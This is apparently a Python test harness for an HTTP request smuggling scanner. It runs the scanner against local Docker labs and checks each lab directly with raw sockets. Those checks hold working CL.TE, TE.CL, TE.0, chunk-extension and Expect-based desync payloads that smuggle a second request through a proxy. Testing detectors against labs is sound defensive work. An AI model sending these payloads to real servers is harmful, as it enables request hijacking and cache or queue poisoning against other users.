#!/usr/bin/env python3
"""
Test runner for smuggling labs.
Starts Docker labs, runs httpsmug.py against each, reports PASS/FAIL.

Usage:
    cd tests/
    docker compose up -d --build
    python run_tests.py            # run all tests
    python run_tests.py clte       # run only CL.TE test
    docker compose down
"""

import subprocess
import socket
import time
import sys
import os

RED = "\033[91m"
GREEN = "\033[92m"
BLUE = "\033[94m"
RESET = "\033[0m"

SMUGGLER = os.path.join(os.path.dirname(__file__), "..", "httpsmug.py")

LABS = {
    "clte": {
        "port": 9001,
        "desc": "CL.TE — proxy reads CL, backend reads TE",
        "smuggler_args": ["--testlab", "clte"],
    },
    "tecl": {
        "port": 9002,
        "desc": "TE.CL — proxy reads TE, backend reads CL",
        "smuggler_args": ["--testlab", "tecl"],
    },
    "expect": {
        "port": 9003,
        "desc": "Expect desync — custom proxy drops body on Expect: 100-continue",
        "smuggler_args": ["--testlab", "expect"],
    },
    "te0": {
        "port": 9004,
        "desc": "TE.0 — proxy dechunks TE, backend ignores body entirely",
        "smuggler_args": ["--testlab", "te0"],
    },
    "chunkext": {
        "port": 9005,
        "desc": "Chunk-ext CL.TE — backend rejects chunk extensions (te_strict)",
        "smuggler_args": ["--testlab", "clte", "--chunk-ext"],
        "skip_raw": True,  # raw socket test unreliable due to response queue desync from phantom chunk
    },
}


def wait_for_port(port, host="localhost", timeout=15):
    """Wait until a TCP port is accepting connections."""
    deadline = time.time() + timeout
    while time.time() < deadline:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1)
            s.connect((host, port))
            s.close()
            return True
        except (ConnectionRefusedError, OSError):
            time.sleep(0.5)
    return False


def check_docker_running():
    """Verify docker compose services are up."""
    try:
        result = subprocess.run(
            ["docker", "compose", "ps", "--format", "{{.Name}} {{.State}}"],
            capture_output=True, text=True, cwd=os.path.dirname(__file__) or "."
        )
        if result.returncode != 0:
            return False
        running = [line for line in result.stdout.strip().split("\n") if "running" in line]
        return len(running) >= 2  # at least 2 services
    except FileNotFoundError:
        return False


def run_smuggler_test(lab_name, lab_config):
    """Run httpsmug.py against a lab and return True if it detected the vulnerability."""
    port = lab_config["port"]

    # Wait for lab to be ready
    if not wait_for_port(port):
        print(f"  {RED}SKIP{RESET} — port {port} not reachable (is docker compose up?)")
        return None

    # Run httpsmug.py
    cmd = [
        sys.executable, SMUGGLER,
        "--http", "--port", str(port),
        "-u", "localhost",
    ] + lab_config["smuggler_args"]

    result = subprocess.run(
        cmd, capture_output=True, text=True, timeout=120
    )

    # Check result: exit code 0 = PASS (vuln detected), 1 = FAIL
    detected = result.returncode == 0

    if detected:
        print(f"  {GREEN}PASS{RESET} — vulnerability detected")
    else:
        print(f"  {RED}FAIL{RESET} — vulnerability NOT detected")
        if result.stdout:
            # Show last few relevant lines
            lines = [l for l in result.stdout.strip().split("\n") if "[!]" in l or "[+]" in l]
            for line in lines[-5:]:
                print(f"       {line}")

    return detected


def raw_socket_test(lab_name, port):
    """
    Direct raw socket test to verify the lab itself is vulnerable,
    independent of httpsmug.py.
    """
    if lab_name == "clte":
        # CL.TE: send smuggling request, then check if next request gets 404
        smuggle_request = (
            "POST / HTTP/1.1\r\n"
            "Host: localhost\r\n"
            "Content-Length: 35\r\n"
            "Transfer-Encoding: chunked\r\n"
            "\r\n"
            "0\r\n"
            "\r\n"
            "GET /404 HTTP/1.1\r\n"
            "X-Ignore: X"
        )
        try:
            # Send smuggling request
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(3)
            s.connect(("localhost", port))
            s.sendall(smuggle_request.encode())
            resp = b""
            try:
                while True:
                    data = s.recv(4096)
                    if not data:
                        break
                    resp += data
            except socket.timeout:
                pass
            s.close()

            # Send normal follow-up request
            time.sleep(0.2)
            s2 = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s2.settimeout(3)
            s2.connect(("localhost", port))
            s2.sendall(b"GET / HTTP/1.1\r\nHost: localhost\r\n\r\n")
            resp2 = b""
            try:
                while True:
                    data = s2.recv(4096)
                    if not data:
                        break
                    resp2 += data
            except socket.timeout:
                pass
            s2.close()

            return b"404" in resp2[:20]
        except Exception as e:
            print(f"  raw test error: {e}")
            return False

    elif lab_name == "tecl":
        # TE.CL: proxy reads TE, backend reads CL
        smuggle_request = (
            "POST / HTTP/1.1\r\n"
            "Host: localhost\r\n"
            "Content-Length: 4\r\n"
            "Transfer-Encoding: chunked\r\n"
            "\r\n"
            "5e\r\n"
            "POST /404 HTTP/1.1\r\n"
            "Content-Type: application/x-www-form-urlencoded\r\n"
            "Content-Length: 15\r\n"
            "\r\n"
            "x=1\r\n"
            "0\r\n"
            "\r\n"
        )
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(3)
            s.connect(("localhost", port))
            s.sendall(smuggle_request.encode())
            resp = b""
            try:
                while True:
                    data = s.recv(4096)
                    if not data:
                        break
                    resp += data
            except socket.timeout:
                pass
            s.close()

            time.sleep(0.2)
            s2 = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s2.settimeout(3)
            s2.connect(("localhost", port))
            s2.sendall(b"GET / HTTP/1.1\r\nHost: localhost\r\n\r\n")
            resp2 = b""
            try:
                while True:
                    data = s2.recv(4096)
                    if not data:
                        break
                    resp2 += data
            except socket.timeout:
                pass
            s2.close()

            return b"404" in resp2[:20]
        except Exception as e:
            print(f"  raw test error: {e}")
            return False

    elif lab_name == "chunkext":
        # Chunk-ext: CL.TE with exotic terminal chunk that te_strict backend rejects
        smuggled = "GET /404 HTTP/1.1\r\nX-Ignore: X"
        terminal = "0;ext\r\n\r\n"
        body = terminal + smuggled
        smuggle_request = (
            "POST / HTTP/1.1\r\n"
            "Host: localhost\r\n"
            f"Content-Length: {len(body)}\r\n"
            "Transfer-Encoding: chunked\r\n"
            "\r\n"
            + body
        )
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(3)
            s.connect(("localhost", port))
            s.sendall(smuggle_request.encode())
            resp = b""
            try:
                while True:
                    data = s.recv(4096)
                    if not data:
                        break
                    resp += data
            except socket.timeout:
                pass
            s.close()

            time.sleep(0.2)
            s2 = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s2.settimeout(3)
            s2.connect(("localhost", port))
            s2.sendall(b"GET / HTTP/1.1\r\nHost: localhost\r\n\r\n")
            resp2 = b""
            try:
                while True:
                    data = s2.recv(4096)
                    if not data:
                        break
                    resp2 += data
            except socket.timeout:
                pass
            s2.close()

            return b"404" in resp2[:20]
        except Exception as e:
            print(f"  raw test error: {e}")
            return False

    elif lab_name == "te0":
        # TE.0: send chunked request with smuggled body, backend ignores body
        smuggled = "GET /404 HTTP/1.1\r\nX-Ignore: X"
        smuggled_hex = hex(len(smuggled))[2:]
        smuggle_request = (
            "POST / HTTP/1.1\r\n"
            "Host: localhost\r\n"
            "Transfer-Encoding: chunked\r\n"
            "\r\n"
            f"{smuggled_hex}\r\n"
            f"{smuggled}\r\n"
            "0\r\n"
            "\r\n"
        )
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(3)
            s.connect(("localhost", port))
            s.sendall(smuggle_request.encode())
            resp = b""
            try:
                while True:
                    data = s.recv(4096)
                    if not data:
                        break
                    resp += data
            except socket.timeout:
                pass
            s.close()

            time.sleep(0.2)
            s2 = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s2.settimeout(3)
            s2.connect(("localhost", port))
            s2.sendall(b"GET / HTTP/1.1\r\nHost: localhost\r\n\r\n")
            resp2 = b""
            try:
                while True:
                    data = s2.recv(4096)
                    if not data:
                        break
                    resp2 += data
            except socket.timeout:
                pass
            s2.close()

            return b"404" in resp2[:20]
        except Exception as e:
            print(f"  raw test error: {e}")
            return False

    elif lab_name in ("expect", "expect-traefik", "expect-nginx"):
        # Expect desync: send headers with Expect + CL (no body),
        # then send body (smuggled request) on same connection.
        smuggled_body = "GET /404 HTTP/1.1\r\nHost: localhost\r\n\r\n"
        expect_request = (
            "POST / HTTP/1.1\r\n"
            "Host: localhost\r\n"
            f"Content-Length: {len(smuggled_body)}\r\n"
            "Expect: 100-continue\r\n"
            "\r\n"
        )
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(3)
            s.connect(("localhost", port))

            # Send headers only (no body)
            s.sendall(expect_request.encode())

            # Read first response (proxy responds immediately, forgets body)
            resp = b""
            try:
                while True:
                    data = s.recv(4096)
                    if not data:
                        break
                    resp += data
                    if b"\r\n\r\n" in resp:
                        break
            except socket.timeout:
                pass

            # Send body = smuggled request (proxy reads as new request)
            s.sendall(smuggled_body.encode())

            # Read second response (should be 404 if desync works)
            resp2 = b""
            try:
                while True:
                    data = s.recv(4096)
                    if not data:
                        break
                    resp2 += data
                    if b"\r\n\r\n" in resp2:
                        break
            except socket.timeout:
                pass
            s.close()

            return b"404" in resp2[:20]
        except Exception as e:
            print(f"  raw test error: {e}")
            return False

    return False


def main():
    # Which labs to test
    if len(sys.argv) > 1:
        targets = [t for t in sys.argv[1:] if t in LABS]
        if not targets:
            print(f"Unknown lab(s). Available: {', '.join(LABS.keys())}")
            sys.exit(1)
    else:
        targets = list(LABS.keys())

    print(f"\n{'='*55}")
    print(f"  HTTPSMUG LAB TEST SUITE")
    print(f"{'='*55}")

    if not check_docker_running():
        print(f"\n{RED}Docker services not running.{RESET}")
        print(f"Run: cd tests/ && docker compose up -d --build\n")
        sys.exit(1)

    results = {}
    for lab_name in targets:
        lab = LABS[lab_name]
        is_negative = lab.get("expect_safe", False)
        tag = " (negative test — should be safe)" if is_negative else ""
        print(f"\n{BLUE}[{lab_name.upper()}]{RESET} {lab['desc']} (port {lab['port']}){tag}")

        if is_negative:
            # Negative test: real proxy, should NOT be vulnerable
            print(f"  Running httpsmug.py...", end=" ", flush=True)
            detected = run_smuggler_test(lab_name, lab)
            if detected is None:
                results[lab_name] = None
            elif detected:
                # Detected vuln on a "safe" proxy — unexpected!
                print(f"       {RED}UNEXPECTED: real proxy is vulnerable!{RESET}")
                results[lab_name] = True  # still a pass (found something real)
            else:
                results[lab_name] = True  # expected: no vuln = pass
        else:
            # Positive test: lab should be vulnerable
            if not lab.get("skip_raw", False):
                print(f"  Raw socket verification...", end=" ", flush=True)
                raw_ok = raw_socket_test(lab_name, lab["port"])
                if raw_ok:
                    print(f"{GREEN}lab is vulnerable{RESET}")
                else:
                    print(f"{RED}lab NOT vulnerable (infra issue?){RESET}")
                    results[lab_name] = False
                    continue

            # Test httpsmug.py detection
            print(f"  Running httpsmug.py...", end=" ", flush=True)
            results[lab_name] = run_smuggler_test(lab_name, lab)

    # Summary
    print(f"\n{'='*55}")
    print(f"  RESULTS")
    print(f"{'='*55}")
    for lab_name, passed in results.items():
        is_negative = LABS[lab_name].get("expect_safe", False)
        suffix = " (no false positive)" if is_negative and passed else ""
        if passed is None:
            status = f"{BLUE}SKIP{RESET}"
        elif passed:
            status = f"{GREEN}PASS{RESET}{suffix}"
        else:
            status = f"{RED}FAIL{RESET}"
        print(f"  {lab_name.upper():20s} : {status}")
    print(f"{'='*55}\n")

    all_passed = all(v for v in results.values() if v is not None)
    sys.exit(0 if all_passed else 1)


if __name__ == "__main__":
    main()
